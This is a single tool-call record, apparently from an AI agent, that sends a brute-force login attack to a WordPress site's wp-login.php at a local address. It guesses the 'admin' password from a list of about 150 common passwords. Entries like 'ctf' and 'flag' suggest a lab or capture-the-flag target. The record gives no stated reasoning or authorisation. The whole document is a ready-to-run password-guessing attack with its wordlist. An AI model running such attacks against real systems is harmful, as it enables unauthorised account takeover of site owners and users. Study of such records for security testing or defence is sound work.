# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"exclude-code":"200,404,500","fuzztag":true,"max-requests":150,"packet":"POST /wp-login.php HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nCookie: wordpress_test_cookie=WP%20Cookie%20check\r\n\r\nlog=admin\u0026pwd={{params(pwd)}}\u0026wp-submit=Log+In\u0026redirect_to=http%3A%2F%2Flocalhost%2Fwp-admin%2F\u0026testcookie=1","variables":{"pwd":["12345678","123456789","1234567890","12345","1234567","abc123","monkey","dragon","sunshine","princess","welcome","welcome1","master","football","baseball","superman","batman","trustno1","shadow","michael","jessica","hunter","ranger","buster","soccer","hockey","killer","george","sexy","andrew","charlie","jordan","harley","freedom","whatever","qazwsx","michael1","chocolate","liverpool","tequila","starwars","pass","passw0rd","p@ssw0rd","P@ssw0rd","Admin123","admin1","administrator","wpadmin","wordpress1","rce","rce123","flag","flag123","test","test123","guest","user","root123","toor","secret","secret123","changeme","letmein1","iloveyou","asdfgh","zxcvbn","qwe123","1q2w3e4r","1qaz2wsx","qwerty123","abc123456","default","docker","mysql","apache","wpuser","wppassword","siteadmin","superadmin","admin2024","admin2026","pass123","pass1234","password1","password123","abcd1234","summer2024","winter2024","wordpress2024","Hello123","hello123","testpassword","testing123","dev123","dev123456","demo","demo123","example","example123","sample","sample123","local","local123","localhost","123123","112233","121212","666666","888888","999999","12341234","aaaaaa","abcabc","qweqwe","asdasd","zxczxc","rootroot","adminadmin","testtest","qwertyuiop","asdfghjkl","1q2w3e","123qwe","a123456","123abc","1a2b3c","password2024","secret!","admin!","wp-admin","wpsite","sandbox","hackme","ctf","ctf123","pwn","pwned","hacker","exploit","security","insecure","vulnerable","unsafe","notsecure","n0tsecure","s3cret","adm1n","passwOrd","Password1","Password12","Password1234","Summer2024!","wp123456","wordpress123","wordpress1234"]}},"identifier":"wp_login_brute2"}
```

